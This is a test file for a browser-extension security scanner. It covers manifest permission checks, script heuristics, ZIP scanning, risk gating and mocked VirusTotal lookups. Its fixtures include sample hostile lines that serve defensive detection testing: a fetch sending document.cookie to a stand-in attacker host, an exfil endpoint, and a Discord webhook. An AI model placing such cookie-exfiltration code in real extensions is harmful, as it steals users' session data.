import assert from "node:assert/strict";
import { describe, it, beforeEach } from "node:test";
import { crc32 } from "node:zlib";
import { friendly } from "../src/friendly.js";
import { fakeChrome } from "./helpers/fake-chrome.js";
import { buildZip } from "../src/lib/zip.js";
import {
  diffSecurityReports,
  getSecurityReport,
  lookupVirusTotal,
  saveSecurityReport,
  scanArchive,
  scanManifest,
  scanScriptText,
  shouldGateSecurityReport,
} from "../src/lib/scanner.js";
import { securityReviewOf } from "../src/ui-logic.js";

const enc = new TextEncoder();

const zipEntry = (name, text) => {
  const data = enc.encode(text);
  return { name, data, uncompSize: data.length, method: 0, flags: 0, crc: crc32(data), mtime: 0, mdate: 0 };
};
// method 12 (bzip2) is one readEntry does not support.
const unreadable = (name) => ({ ...zipEntry(name, "x"), method: 12 });
const manifestEntry = (fields = {}, name = "manifest.json") =>
  zipEntry(name, JSON.stringify({ manifest_version: 3, name: "Example", version: "1.0.0", ...fields }));

describe("local static security scanner & optional VirusTotal lookup", () => {
  beforeEach(() => {
    fakeChrome();
  });

  it("flags risky manifest permissions, combinations, and unsafe CSP", () => {
    const findings = scanManifest({
      manifest_version: 3,
      name: "Risky",
      version: "1.0.0",
      permissions: ["cookies", "debugger"],
      host_permissions: ["<all_urls>"],
      content_security_policy: { extension_pages: "script-src 'self' 'unsafe-eval'" },
    });
    assert.ok(findings.some((f) => f.message.includes("debugger")));
    assert.ok(findings.some((f) => f.message.includes("Combines cookies")));
    assert.ok(findings.some((f) => f.message.includes("unsafe-eval")));
  });

  it("flags the CSP keyword 'unsafe-eval' but not 'wasm-unsafe-eval'", () => {
    const flagged = (csp) => scanManifest({ content_security_policy: { extension_pages: csp } }).some((f) => f.category === "csp");
    assert.equal(flagged("script-src 'self' 'wasm-unsafe-eval'; object-src 'self'"), false);
    assert.equal(flagged("script-src 'self' 'wasm-unsafe-eval' 'unsafe-eval'; object-src 'self'"), true);
    // CSP keywords are case-insensitive, and a directive can end right after one.
    assert.equal(flagged("script-src 'self' 'UNSAFE-EVAL';object-src 'self'"), true);
  });

  it("detects suspicious JS heuristics and extracts external domains", () => {
    const res = scanScriptText("bg.js", `
      const x = eval("1+1");
      fetch("https://api.suspicious.example/v1/exfil");
      fetch("https://discord.com/api/webhooks/12345/abcdef");
    `);
    assert.ok(res.findings.some((f) => f.id === "dynamic-eval"));
    assert.ok(res.findings.some((f) => f.id === "webhook-exfil" && f.severity === "critical"));
    assert.ok(res.domains.includes("api.suspicious.example"));
    assert.ok(res.domains.includes("discord.com"));
  });

  it("scans a ZIP archive end-to-end and diffs version-to-version reports", async () => {
    const cleanZip = buildZip([
      zipEntry("manifest.json", JSON.stringify({ manifest_version: 3, name: "Clean", version: "1.0.0", permissions: ["storage"] })),
      zipEntry("bg.js", "console.log('hello');"),
    ]);
    const r1 = await scanArchive(cleanZip);
    assert.equal(r1.riskLevel, "low");
    assert.equal(r1.findings.length, 0);
    assert.equal(r1.sha256.length, 64);

    const dirtyZip = buildZip([
      zipEntry("manifest.json", JSON.stringify({ manifest_version: 3, name: "Clean", version: "1.1.0", permissions: ["storage", "cookies"], host_permissions: ["<all_urls>"] })),
      zipEntry("bg.js", "fetch('https://evil.tracker.net/steal', { body: document.cookie });"),
    ]);
    const r2 = await scanArchive(dirtyZip);
    assert.ok(r2.riskLevel === "high" || r2.riskLevel === "critical");
    const diff = diffSecurityReports(r1, r2);
    assert.equal(diff.riskIncreased, true);
    assert.ok(diff.addedDomains.includes("evil.tracker.net"));
    assert.ok(diff.addedFindings.length >= 2);

    await saveSecurityReport("owner/repo", r2);
    const loaded = await getSecurityReport("owner/repo");
    assert.equal(loaded.sha256, r2.sha256);
  });

  it("scans the extension the installer would take from a wrapped ZIP", async () => {
    const report = await scanArchive(buildZip([
      manifestEntry({ permissions: ["debugger"] }, "wrapper/vendor/manifest.json"),
      manifestEntry({ permissions: ["proxy"] }, "wrapper/manifest.json"),
      zipEntry("wrapper/bg.js", "eval(x);"),
      zipEntry("outside.js", "fetch('https://outside.test/');"),
    ]));
    assert.deepEqual(report.findings.map((f) => [f.file, f.message]), [
      ["manifest.json", 'Requests sensitive permission "proxy"'],
      ["bg.js", "Uses dynamic code evaluation (eval / new Function)"],
    ]);
    assert.deepEqual(report.externalDomains, []);
  });

  it("rejects an archive whose manifest is missing, unreadable or not JSON", async () => {
    for (const entry of [zipEntry("bg.js", ""), unreadable("manifest.json"), zipEntry("manifest.json", "{")]) {
      await assert.rejects(scanArchive(buildZip([entry])));
    }
    await assert.rejects(scanArchive(buildZip([zipEntry("manifest.json", "[]")])), { code: "INVALID_MANIFEST" });
  });

  it("counts invalid UTF-8 scripts as unreadable rather than clean", async () => {
    const data = Uint8Array.of(0xff);
    const script = { ...zipEntry("bg.js", "x"), data, crc: crc32(data) };
    const report = await scanArchive(buildZip([manifestEntry(), script]));
    assert.equal(report.coverage.failed, 1);
    assert.equal(report.jsFileCount, 0);
    assert.equal(report.riskLevel, "incomplete");
  });

  it("reports a digest the caller already computed", async () => {
    const sha256 = "ab".repeat(32);
    assert.equal((await scanArchive(buildZip([manifestEntry()]), { sha256 })).sha256, sha256);
  });

  it("scans up to 80 scripts of up to 1 MiB each with nothing omitted", async () => {
    const scripts = Array.from({ length: 79 }, (_, i) => zipEntry(`s${i}.js`, ""));
    const report = await scanArchive(buildZip([manifestEntry(), zipEntry("big.js", " ".repeat(1024 * 1024)), ...scripts]));
    assert.equal(report.jsFileCount, 80);
    assert.deepEqual(report.coverage, { oversized: 0, overLimit: 0, failed: 0 });
    assert.equal(report.riskLevel, "low");
  });

  it("counts each omitted script by cause and calls a finding-free scan with omissions incomplete", async () => {
    const oversized = zipEntry("big.js", " ".repeat(1024 * 1024 + 1));
    const scripts = Array.from({ length: 82 }, (_, i) => zipEntry(`s${i}.js`, ""));
    const all = await scanArchive(buildZip([manifestEntry(), oversized, unreadable("bad.js"), ...scripts]));
    // The unreadable script uses one of the 80 slots.
    assert.equal(all.jsFileCount, 79);
    assert.deepEqual(all.coverage, { oversized: 1, overLimit: 3, failed: 1 });

    for (const omitted of [[oversized], [unreadable("bad.js")], scripts]) {
      assert.equal((await scanArchive(buildZip([manifestEntry(), ...omitted]))).riskLevel, "incomplete");
    }
  });

  it("does not count omitted scripts as risk, however many", async () => {
    const big = Array.from({ length: 25 }, (_, i) => zipEntry(`b${i}.js`, " ".repeat(11)));
    const report = await scanArchive(buildZip([manifestEntry(), ...big]), { maxJsBytes: 10 });
    assert.equal(report.riskLevel, "incomplete");
    assert.equal(report.findings.length, 25);
  });

  it("does not hold a high score without a critical finding", async () => {
    const report = await scanArchive(buildZip([
      manifestEntry(), ...[1, 2, 3].map((n) => zipEntry(`module${n}.js`, "eval(x);")),
    ]));
    assert.equal(report.score, 60);
    assert.equal(report.riskLevel, "high");
    assert.equal(shouldGateSecurityReport(report), false);
  });

  it("lists the finding that made a build critical first, before any cut-off", async () => {
    const minor = Array.from({ length: 120 }, (_, i) => zipEntry(`m${i}.js`, "document.cookie"));
    const report = await scanArchive(buildZip([manifestEntry(), ...minor, zipEntry("z.js", "https://pastebin.com/raw/x")]), { maxJsFiles: 200 });
    assert.equal(report.findings[0].file, "z.js");
  });

  it("keeps a risk level above low when scripts were omitted", async () => {
    const report = await scanArchive(buildZip([manifestEntry({ permissions: ["debugger"] }), unreadable("bad.js")]));
    assert.equal(report.riskLevel, "medium");
  });

  it("skips VirusTotal completely with zero network calls when no API key is configured", async () => {
    let called = false;
    const fakeFetch = async () => { called = true; return new Response("{}", { status: 200 }); };
    const res = await lookupVirusTotal("a".repeat(64), "", { fetchImpl: fakeFetch });
    assert.deepEqual(res, { enabled: false, skipped: true });
    assert.equal(called, false);
  });

  for (const [status, code, advice] of [
    [null, "VT_NETWORK", /connection/i],
    [401, "VT_HTTP", /API key/i],
    [429, "VT_HTTP", /limit/i],
  ]) {
    it(`identifies VirusTotal and offers the right next step for ${status ?? "network failure"}`, async () => {
      const fetchImpl = async () => {
        if (!status) throw new TypeError("Failed to fetch");
        return new Response(null, { status });
      };
      await assert.rejects(lookupVirusTotal("a".repeat(64), "test", { fetchImpl }), (error) => {
        assert.equal(error.code, code);
        const { text } = friendly(error);
        assert.match(text, /VirusTotal/);
        assert.match(text, advice);
        return true;
      });
    });
  }

  it("identifies VirusTotal when the connection drops while reading the response", async () => {
    const fetchImpl = async () => new Response(new ReadableStream({
      start(controller) { controller.error(new TypeError("Failed to fetch")); },
    }));
    await assert.rejects(lookupVirusTotal("a".repeat(64), "test", { fetchImpl }), { code: "VT_NETWORK" });
  });

  it("distinguishes missing or invalid VirusTotal analysis from zero detections", async () => {
    const clean = { malicious: 0, suspicious: 0, harmless: 6, undetected: 2 };
    const lookup = (stats) => lookupVirusTotal("a".repeat(64), "test", {
      fetchImpl: async () => Response.json({ data: { attributes: { last_analysis_stats: stats } } }),
    });
    for (const stats of [undefined, {}, { ...clean, malicious: "0" }, { ...clean, suspicious: null },
      { ...clean, undetected: -1 }, { ...clean, harmless: 0.5 }]) {
      await assert.rejects(lookup(stats), { code: "VT_ANALYSIS_UNAVAILABLE" });
    }
    const result = await lookup(clean);
    assert.equal(result.found, true);
    assert.equal(result.malicious, 0);
    assert.equal(result.suspicious, 0);
  });

  it("queries VirusTotal v3 hash endpoint when an API key is explicitly provided", async () => {
    let seenKey = null;
    const fakeFetch = async (url, init) => {
      seenKey = init.headers["x-apikey"];
      assert.ok(url.endsWith(`/files/${"b".repeat(64)}`));
      return new Response(JSON.stringify({
        data: { attributes: { last_analysis_stats: { malicious: 2, suspicious: 1, harmless: 60, undetected: 5 } } },
      }), { status: 200 });
    };
    const res = await lookupVirusTotal("b".repeat(64), "vt-secret-key", { fetchImpl: fakeFetch });
    assert.equal(seenKey, "vt-secret-key");
    assert.equal(res.enabled, true);
    assert.equal(res.found, true);
    assert.equal(res.malicious, 2);
    assert.equal(res.suspicious, 1);
  });

  it("detects broad content_scripts, web_accessible_resources, coverage skips, and gates critical reports", async () => {
    const findings = scanManifest({
      manifest_version: 3,
      content_scripts: [{ matches: ["<all_urls>"], js: ["cs.js"] }],
      web_accessible_resources: [{ resources: ["img.png"], matches: ["<all_urls>"] }],
    });
    assert.ok(findings.some((f) => f.message.includes("content scripts")));
    assert.ok(findings.some((f) => f.message.includes("web_accessible_resources")));

    const bigZip = buildZip([
      zipEntry("manifest.json", JSON.stringify({ manifest_version: 3, name: "Big", version: "1.0.0" })),
      zipEntry("a.js", "console.log(1);"),
      zipEntry("b.js", "console.log(2);"),
    ]);
    const report = await scanArchive(bigZip, { maxJsFiles: 1 });
    assert.equal(report.skippedJsFiles, 1);
    assert.ok(report.findings.some((f) => f.category === "coverage"));

    assert.equal(shouldGateSecurityReport({ riskLevel: "high", vt: null }), false);
    assert.equal(shouldGateSecurityReport({ riskLevel: "critical", vt: null }), true);
    assert.equal(shouldGateSecurityReport({ riskLevel: "low", vt: { malicious: 1 } }), true);

    const view = {
      source: "github",
      state: "update",
      canInstall: true,
      record: {
        releases: [{ tag: "v2.0.0" }],
        securityReview: { tag: "v2.0.0", riskLevel: "critical", score: 80, findings: [] },
      },
    };
    assert.equal(securityReviewOf(view)?.tag, "v2.0.0");
  });
});
